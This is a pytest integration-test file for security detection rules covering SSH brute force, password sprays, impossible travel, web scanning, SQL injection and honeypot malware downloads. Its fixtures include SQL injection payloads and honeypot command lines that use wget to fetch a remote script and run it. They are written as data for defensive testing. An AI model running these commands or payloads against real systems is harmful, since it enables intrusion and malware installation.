"""Integration tests: load crafted events, run one rule, assert on the alerts.

Each test runs inside a transaction that is rolled back, so the database is
left exactly as it was. Every rule gets a positive case AND a negative case
(just under the threshold) - the negative cases are what catch false positives.
"""
from .conftest import T0, at, requires_db, ssh, web

pytestmark = requires_db


def run_rule(db, fn):
    return db.execute(f"SELECT {fn}(%s) AS n", (T0,)).fetchone()["n"]


def alerts_for(db, slug):
    return db.execute(
        "SELECT * FROM v_alerts WHERE rule_slug = %s AND first_seen >= %s ORDER BY first_seen", (slug, T0)
    ).fetchall()


# --- brute force -------------------------------------------------------------
def test_brute_force_detected(db, load):
    load("ssh", [ssh(at(i * 5), "Failed password for root from 203.0.113.5 port 1 ssh2") for i in range(12)])
    assert run_rule(db, "detect_ssh_brute_force") == 1
    [alert] = alerts_for(db, "ssh_brute_force")
    assert str(alert["src_ip"]) == "203.0.113.5" and alert["event_count"] == 12


def test_brute_force_below_threshold_is_ignored(db, load):
    load("ssh", [ssh(at(i * 5), "Failed password for root from 203.0.113.5 port 1 ssh2") for i in range(9)])
    assert run_rule(db, "detect_ssh_brute_force") == 0


def test_slow_attempts_split_into_separate_bursts(db, load):
    # 12 failures but 2 minutes apart: never 10 in one burst
    load("ssh", [ssh(at(i * 120), "Failed password for root from 203.0.113.5 port 1 ssh2") for i in range(12)])
    assert run_rule(db, "detect_ssh_brute_force") == 0


def _burst(start_s, n=12, ip="203.0.113.5"):
    return [ssh(at(start_s + i * 5), f"Failed password for root from {ip} port 1 ssh2") for i in range(n)]


def test_returning_attacker_is_one_campaign_alert(db, load):
    # 3 bursts, hours apart: the same attacker coming back -> 1 alert, not 3
    load("ssh", _burst(0) + _burst(2 * 3600) + _burst(9 * 3600))
    assert run_rule(db, "detect_ssh_brute_force") == 1
    [alert] = alerts_for(db, "ssh_brute_force")
    assert alert["details"]["bursts"] == 3 and alert["event_count"] == 36


def test_attacker_gone_for_days_starts_a_new_campaign(db, load):
    load("ssh", _burst(0) + _burst(3 * 86400))
    assert run_rule(db, "detect_ssh_brute_force") == 2


def test_campaign_grows_when_attacker_returns_in_a_later_upload(db, load):
    load("ssh", _burst(0))
    assert run_rule(db, "detect_ssh_brute_force") == 1
    load("ssh", _burst(3600))   # second upload, 1 hour later
    # incremental run (only the new data's window): extends the alert, no new one
    assert db.execute("SELECT detect_ssh_brute_force(%s) AS n", (at(3600),)).fetchone()["n"] == 0
    [alert] = alerts_for(db, "ssh_brute_force")
    assert alert["details"]["bursts"] == 2 and alert["event_count"] == 24


def test_attacker_rotating_ips_in_one_subnet_is_one_alert(db, load):
    # three addresses in 198.51.100.0/24 take turns, an hour apart
    load("ssh", _burst(0, ip="198.51.100.10") + _burst(3600, ip="198.51.100.11")
         + _burst(7200, ip="198.51.100.12"))
    assert run_rule(db, "detect_ssh_brute_force") == 1
    [alert] = alerts_for(db, "ssh_brute_force")
    assert str(alert["src_network"]) == "198.51.100.0/24"
    assert alert["details"]["attacking_ips"] == 3 and alert["event_count"] == 36


def test_different_subnets_stay_separate(db, load):
    load("ssh", _burst(0, ip="198.51.100.10") + _burst(60, ip="203.0.113.10"))
    assert run_rule(db, "detect_ssh_brute_force") == 2


def test_single_ip_campaign_is_narrowed_to_that_ip(db, load):
    load("ssh", _burst(0, ip="198.51.100.10"))
    run_rule(db, "detect_ssh_brute_force")
    [alert] = alerts_for(db, "ssh_brute_force")
    assert str(alert["src_network"]) == "198.51.100.10/32"   # doesn't claim the whole /24


def test_login_from_neighbour_ip_after_subnet_brute_force_is_compromise(db, load):
    # brute force from .10 and .11, then the attacker logs in from .12 - same network
    lines = _burst(0, ip="198.51.100.10") + _burst(120, ip="198.51.100.11")
    lines.append(ssh(at(300), "Accepted password for deploy from 198.51.100.12 port 1 ssh2"))
    load("ssh", lines)
    run_rule(db, "detect_ssh_brute_force")
    assert run_rule(db, "detect_compromise_after_brute_force") == 1
    [alert] = alerts_for(db, "compromise_after_brute_force")
    assert alert["details"]["login_ip"] == "198.51.100.12"


# --- severity is scored per alert --------------------------------------------------
def test_small_brute_force_is_low(db, load):
    load("ssh", _burst(0, n=20))
    run_rule(db, "detect_ssh_brute_force")
    [alert] = alerts_for(db, "ssh_brute_force")
    assert alert["severity"] == "low"   # the rule's default is "high"; this attack is small


def test_large_brute_force_is_medium_then_high(db, load):
    load("ssh", _burst(0, n=150))
    run_rule(db, "detect_ssh_brute_force")
    assert alerts_for(db, "ssh_brute_force")[0]["severity"] == "medium"
    load("ssh", _burst(1000, n=900))                 # same campaign grows past 1,000
    run_rule(db, "detect_ssh_brute_force")
    [alert] = alerts_for(db, "ssh_brute_force")
    assert alert["severity"] == "high" and alert["severity_reason"] == "1,000+ attempts"


def test_brute_force_on_a_real_account_is_high_even_if_small(db, load):
    lines = [ssh(at(-86400), "Accepted password for nc_alice from 66.30.1.1 port 1 ssh2")]   # a real user
    lines += [ssh(at(i * 5), "Failed password for nc_alice from 203.0.113.5 port 1 ssh2") for i in range(12)]
    load("ssh", lines)
    run_rule(db, "detect_ssh_brute_force")
    [alert] = alerts_for(db, "ssh_brute_force")
    assert alert["severity"] == "high"
    assert alert["details"]["real_accounts_targeted"] == ["nc_alice"]


def test_known_bad_ip_raises_severity_one_level(db, load):
    load("ssh", _burst(0, n=20, ip="8.8.4.4"))
    run_rule(db, "detect_ssh_brute_force")
    assert alerts_for(db, "ssh_brute_force")[0]["severity"] == "low"
    # threat intel arrives AFTER detection - no re-scoring needed, the view applies it
    db.execute("INSERT INTO ip_reputation (ip, abuse_confidence) VALUES ('8.8.4.4', 100)")
    [alert] = alerts_for(db, "ssh_brute_force")
    assert alert["severity"] == "medium" and alert["intel_boosted"] is True


def test_detection_is_idempotent(db, load):
    load("ssh", [ssh(at(i * 5), "Failed password for root from 203.0.113.5 port 1 ssh2") for i in range(12)])
    assert run_rule(db, "detect_ssh_brute_force") == 1
    assert run_rule(db, "detect_ssh_brute_force") == 0   # second run: no duplicates
    assert len(alerts_for(db, "ssh_brute_force")) == 1


# --- compromise ---------------------------------------------------------------
def test_success_after_brute_force_is_critical(db, load):
    lines = [ssh(at(i * 3), "Failed password for deploy from 203.0.113.9 port 1 ssh2") for i in range(15)]
    lines.append(ssh(at(60), "Accepted password for deploy from 203.0.113.9 port 1 ssh2"))
    load("ssh", lines)
    run_rule(db, "detect_ssh_brute_force")
    assert run_rule(db, "detect_compromise_after_brute_force") == 1
    [alert] = alerts_for(db, "compromise_after_brute_force")
    assert alert["severity"] == "critical" and alert["username"] == "deploy"


# --- password spray -----------------------------------------------------------
def test_password_spray(db, load):
    users = ["admin", "test", "oracle", "guest", "pi", "ftp"]
    load("ssh", [ssh(at(i * 70), f"Failed password for invalid user {u} from 203.0.113.7 port 1 ssh2")
                 for i, u in enumerate(users)])
    assert run_rule(db, "detect_password_spray") >= 1


def test_long_slow_spray_is_one_alert_not_several(db, load):
    # 21 usernames, 70 seconds apart = a ~24 minute spray. Fixed 10-minute
    # buckets used to split this into 3 alerts; gaps-and-islands keeps it whole.
    users = [f"user{i}" for i in range(21)]
    load("ssh", [ssh(at(i * 70), f"Failed password for invalid user {u} from 203.0.113.7 port 1 ssh2")
                 for i, u in enumerate(users)])
    assert run_rule(db, "detect_password_spray") == 1
    [alert] = alerts_for(db, "password_spray")
    assert alert["event_count"] == 21 and alert["details"]["distinct_users"] == 21


def _spray(start_s, prefix, n=6, ip="203.0.113.7"):
    return [ssh(at(start_s + i * 60), f"Failed password for invalid user {prefix}{i} from {ip} port 1 ssh2")
            for i in range(n)]


def test_repeated_sprays_from_one_ip_are_one_campaign_alert(db, load):
    # two sprays an hour apart (separate sprays: the pause is > 5 min), same campaign
    load("ssh", _spray(0, "a") + _spray(3600, "b"))
    assert run_rule(db, "detect_password_spray") == 1
    [alert] = alerts_for(db, "password_spray")
    assert alert["details"]["sprays"] == 2 and alert["details"]["distinct_users"] == 12


def test_spray_days_later_is_a_new_campaign(db, load):
    load("ssh", _spray(0, "a") + _spray(3 * 86400, "b"))
    assert run_rule(db, "detect_password_spray") == 2


def test_spray_campaign_grows_across_uploads(db, load):
    load("ssh", _spray(0, "a"))
    assert run_rule(db, "detect_password_spray") == 1
    load("ssh", _spray(7200, "b"))
    assert db.execute("SELECT detect_password_spray(%s) AS n", (at(7200),)).fetchone()["n"] == 0
    [alert] = alerts_for(db, "password_spray")
    assert alert["details"]["sprays"] == 2 and alert["event_count"] == 12


def test_many_tries_against_one_user_is_not_a_spray(db, load):
    load("ssh", [ssh(at(i * 70), "Failed password for root from 203.0.113.7 port 1 ssh2") for i in range(8)])
    assert run_rule(db, "detect_password_spray") == 0


# --- impossible travel ---------------------------------------------------------
def test_impossible_travel(db, load):
    load("ssh", [
        ssh(at(0),       "Accepted password for bob from 66.30.1.1 port 1 ssh2"),    # New York
        ssh(at(20 * 60), "Accepted password for bob from 85.140.1.1 port 1 ssh2"),   # Moscow, 20 min later
    ])
    assert run_rule(db, "detect_impossible_travel") == 1
    [alert] = alerts_for(db, "impossible_travel")
    assert alert["details"]["from_city"] == "New York" and alert["details"]["to_city"] == "Moscow"


def test_plausible_travel_is_ignored(db, load):
    load("ssh", [
        ssh(at(0),            "Accepted password for bob from 66.30.1.1 port 1 ssh2"),   # New York
        ssh(at(12 * 3600),    "Accepted password for bob from 81.2.1.1 port 1 ssh2"),    # London, 12h later
    ])
    assert run_rule(db, "detect_impossible_travel") == 0


# --- new country ------------------------------------------------------------------
def _logins(user, ip_seconds):
    return [ssh(at(s), f"Accepted password for {user} from {ip} port 1 ssh2") for ip, s in ip_seconds]


def test_first_login_from_new_country(db, load):
    history = [("66.30.1.1", i * 86400) for i in range(5)]          # 5 days of New York logins
    load("ssh", _logins("nc_user", history + [("81.2.1.1", 6 * 86400)]))  # then London
    assert run_rule(db, "detect_new_country_login") == 1
    [alert] = alerts_for(db, "new_country_login")
    assert alert["username"] == "nc_user"
    assert alert["details"]["country"] == "GB" and alert["details"]["previous_countries"] == ["US"]


def test_new_country_needs_a_baseline(db, load):
    # only 2 earlier logins: not enough history to call London unusual
    load("ssh", _logins("nc_user", [("66.30.1.1", 0), ("66.30.1.1", 86400), ("81.2.1.1", 2 * 86400)]))
    assert run_rule(db, "detect_new_country_login") == 0


def test_new_city_same_country_is_ignored(db, load):
    history = [("66.30.1.1", i * 86400) for i in range(5)]           # New York
    load("ssh", _logins("nc_user", history + [("98.40.1.1", 6 * 86400)]))  # San Francisco, still US
    assert run_rule(db, "detect_new_country_login") == 0


def test_new_country_alerts_only_once(db, load):
    history = [("66.30.1.1", i * 86400) for i in range(5)]
    london = [("81.2.1.1", 6 * 86400), ("81.2.1.2", 7 * 86400)]
    load("ssh", _logins("nc_user", history + london))
    assert run_rule(db, "detect_new_country_login") == 1
    assert run_rule(db, "detect_new_country_login") == 0


# --- web ------------------------------------------------------------------------
def test_web_scanning(db, load):
    load("web", [web(at(i), "198.51.100.4", f"/hidden{i}", 404) for i in range(40)])
    assert run_rule(db, "detect_web_scanning") == 1


def test_long_scan_is_one_alert(db, load):
    # 300 404s, 5s apart = a 25-minute scan. Fixed 5-minute buckets used to
    # split this into ~5 alerts; gaps-and-islands keeps it whole.
    load("web", [web(at(i * 5), "198.51.100.4", f"/p{i}", 404) for i in range(300)])
    assert run_rule(db, "detect_web_scanning") == 1
    [alert] = alerts_for(db, "web_scanning")
    assert alert["event_count"] == 300


def test_slow_trickle_of_404s_is_ignored(db, load):
    # 40 404s but one every 50s (~1.2/min): a broken link, not a scanner
    load("web", [web(at(i * 50), "198.51.100.4", "/old-page", 404) for i in range(40)])
    assert run_rule(db, "detect_web_scanning") == 0


def test_normal_404s_are_ignored(db, load):
    load("web", [web(at(i * 20), "198.51.100.4", "/missing", 404) for i in range(10)])
    assert run_rule(db, "detect_web_scanning") == 0


def test_sql_injection_payloads(db, load):
    load("web", [
        web(at(1), "198.51.100.8", "/products?id=1+UNION+SELECT+password+FROM+users"),
        web(at(2), "198.51.100.8", "/search?q=%27%20or%201=1--"),
        web(at(3), "198.51.100.8", "/item?id=1%20AND%20SLEEP(5)"),
    ])
    assert run_rule(db, "detect_sql_injection") == 1
    [alert] = alerts_for(db, "sql_injection_attempt")
    assert alert["event_count"] == 3


def test_benign_paths_are_not_sql_injection(db, load):
    load("web", [
        web(at(1), "198.51.100.8", "/blog/union-station-review"),
        web(at(2), "198.51.100.8", "/search?q=select+a+jacket"),
        web(at(3), "198.51.100.8", "/products?sort=price&order=asc"),
    ])
    assert run_rule(db, "detect_sql_injection") == 0


# --- honeypot: malware download attempts ------------------------------------------
def _cowrie_line(t, **rec):
    import json
    return json.dumps({"timestamp": t.isoformat(), "src_ip": "45.95.168.12", "session": "s1", **rec})


def test_malware_download_attempt_is_detected(db, load):
    load("honeypot", [
        _cowrie_line(at(0), eventid="cowrie.login.success", username="root", password="admin"),
        _cowrie_line(at(5), eventid="cowrie.command.input", input="uname -a; cat /proc/cpuinfo"),
        _cowrie_line(at(9), eventid="cowrie.command.input",
                     input="cd /tmp && wget http://203.0.113.66/x86.sh; chmod +x x86.sh; ./x86.sh"),
        _cowrie_line(at(11), eventid="cowrie.session.file_download", url="http://203.0.113.66/x86.sh"),
    ])
    assert run_rule(db, "detect_malware_download") == 1
    [alert] = alerts_for(db, "malware_download")
    assert alert["details"]["files_fetched"] == 1
    assert alert["details"]["urls"] == ["http://203.0.113.66/x86.sh"]


def test_recon_commands_alone_are_not_malware(db, load):
    load("honeypot", [
        _cowrie_line(at(0), eventid="cowrie.command.input", input="uname -a"),
        _cowrie_line(at(1), eventid="cowrie.command.input", input="cat /proc/cpuinfo | grep name"),
        _cowrie_line(at(2), eventid="cowrie.command.input", input="echo wgetting is fine"),   # 'wget' not as a command
    ])
    assert run_rule(db, "detect_malware_download") == 0


def test_script_written_in_the_shell_is_not_malware(db, load):
    # the real pattern from the honeypot: bots test whether they can create and
    # run a script (honeypot detection). Cowrie logs the redirect as a
    # file_download event with no URL - that must not raise a T1105 alert.
    load("honeypot", [
        _cowrie_line(at(0), eventid="cowrie.command.input",
                     input='printf "#!/bin/bash\\necho \\"xxxxxx\\"\\n" > filter && chmod +x filter && ./filter'),
        _cowrie_line(at(1), eventid="cowrie.session.file_download", destfile="/root/filter",
                     outfile="var/lib/cowrie/downloads/af77", shasum="af77",
                     message="Saved redir contents with SHA-256 af77"),
    ])
    assert run_rule(db, "detect_malware_download") == 0


def test_scp_upload_is_malware_delivery(db, load):
    load("honeypot", [
        _cowrie_line(at(0), eventid="cowrie.session.file_upload", filename="kinsing",
                     outfile="var/lib/cowrie/downloads/9f3c", shasum="9f3c"),
    ])
    assert run_rule(db, "detect_malware_download") == 1
    [alert] = alerts_for(db, "malware_download")
    assert (alert["details"]["files_fetched"], alert["details"]["uploads"]) == (1, ["kinsing"])


# --- malware severity comes from what was actually captured -----------------------
ELF_SHA, HTML_SHA, TINY_SCRIPT_SHA = "e" * 64, "a" * 64, "5" * 64


def _sample(db, sha, size, file_type):
    db.execute("INSERT INTO malware_samples (sha256, size_bytes, file_type) VALUES (%s, %s, %s)",
               (sha, size, file_type))


def _severity(db):
    [alert] = alerts_for(db, "malware_download")
    return alert["severity"], alert["details"]["severity_reason"]


def test_captured_executable_is_high(db, load):
    _sample(db, ELF_SHA, 108016, "ELF 32-bit LSB executable, ARM, EABI4 version 1 (SYSV), statically linked")
    load("honeypot", [_cowrie_line(at(0), eventid="cowrie.session.file_download",
                                   url="http://203.0.113.66/arm7", shasum=ELF_SHA)])
    assert run_rule(db, "detect_malware_download") == 1
    assert _severity(db)[0] == "high"


def test_download_test_against_a_web_page_is_medium(db, load):
    # bots check whether a box can download at all by fetching from 1.1.1.1
    # (Cloudflare DNS) - Cowrie gets a web page back, not malware
    _sample(db, HTML_SHA, 2153, "HTML document, ASCII text")
    load("honeypot", [_cowrie_line(at(0), eventid="cowrie.session.file_download",
                                   url="http://1.1.1.1/wget.sh", shasum=HTML_SHA)])
    run_rule(db, "detect_malware_download")
    assert _severity(db) == ("medium", "downloaded files, none executable (likely a download test)")


def test_failed_downloads_are_low(db, load):
    load("honeypot", [
        _cowrie_line(at(0), eventid="cowrie.command.input", input="wget http://203.0.113.9/x86 -O- | sh"),
        _cowrie_line(at(1), eventid="cowrie.session.file_download.failed", url="http://203.0.113.9/x86"),
    ])
    run_rule(db, "detect_malware_download")
    assert _severity(db)[0] == "low"


def test_echo_loaded_binary_is_malware(db, load):
    # the "echo loader": no wget on the box, so the bot writes the ELF byte by byte
    _sample(db, ELF_SHA, 1536, "ELF 32-bit LSB executable, ARM, version 1 (ARM), statically linked, stripped")
    load("honeypot", [_cowrie_line(at(0), eventid="cowrie.session.file_download", destfile="/tmp/.x",
                                   outfile=f"var/lib/cowrie/downloads/{ELF_SHA}", shasum=ELF_SHA)])
    assert run_rule(db, "detect_malware_download") == 1
    assert _severity(db)[0] == "high"


def test_written_test_script_is_still_not_malware(db, load):
    _sample(db, TINY_SCRIPT_SHA, 26, "Bourne-Again shell script, ASCII text executable")
    load("honeypot", [_cowrie_line(at(0), eventid="cowrie.session.file_download", destfile="/root/filter",
                                   outfile=f"var/lib/cowrie/downloads/{TINY_SCRIPT_SHA}", shasum=TINY_SCRIPT_SHA)])
    assert run_rule(db, "detect_malware_download") == 0


def test_alert_is_regraded_when_sample_metadata_arrives_later(db, load):
    load("honeypot", [_cowrie_line(at(0), eventid="cowrie.session.file_download",
                                   url="http://203.0.113.66/arm7", shasum=ELF_SHA)])
    run_rule(db, "detect_malware_download")
    assert _severity(db)[0] == "medium"        # captured, type not known yet
    _sample(db, ELF_SHA, 108016, "ELF 32-bit LSB executable, ARM")
    run_rule(db, "detect_malware_download")
    assert _severity(db)[0] == "high"


def test_honeypot_logins_never_count_as_real_compromise(db, load):
    # bots "succeed" on the honeypot all the time - that must not raise the critical alert
    lines = [_cowrie_line(at(i * 3), eventid="cowrie.login.failed", username="root", password=str(i))
             for i in range(15)]
    lines.append(_cowrie_line(at(50), eventid="cowrie.login.success", username="root", password="admin"))
    load("honeypot", lines)
    assert run_rule(db, "detect_ssh_brute_force") == 1          # the brute force IS real
    assert run_rule(db, "detect_compromise_after_brute_force") == 0


# --- honeypot sessions (mv_sessions) ---------------------------------------------
def test_session_summary_follows_one_attack(db, load):
    s = {"session": "5e55105e5510"}
    load("honeypot", [
        _cowrie_line(at(0), eventid="cowrie.session.connect", protocol="telnet", **s),
        _cowrie_line(at(1), eventid="cowrie.login.failed", username="root", password="root", **s),
        _cowrie_line(at(2), eventid="cowrie.login.success", username="root", password="1234", **s),
        _cowrie_line(at(3), eventid="cowrie.command.input", input="uname -a", **s),
        _cowrie_line(at(9), eventid="cowrie.session.file_download", url="http://203.0.113.66/mips",
                     shasum=ELF_SHA, **s),
    ])
    _sample(db, ELF_SHA, 50000, "ELF 32-bit MSB executable, MIPS")
    db.execute("SELECT refresh_sessions()")
    row = db.execute("SELECT * FROM mv_sessions WHERE session_id = %s", (s["session"],)).fetchone()
    assert (row["protocol"], row["failed_logins"], row["login_username"], row["login_password"]) == \
           ("telnet", 1, "root", "1234")
    assert (row["commands"], row["files"], row["malware"]) == (1, 1, True)
    assert (row["last_event_at"] - row["started_at"]).total_seconds() == 9
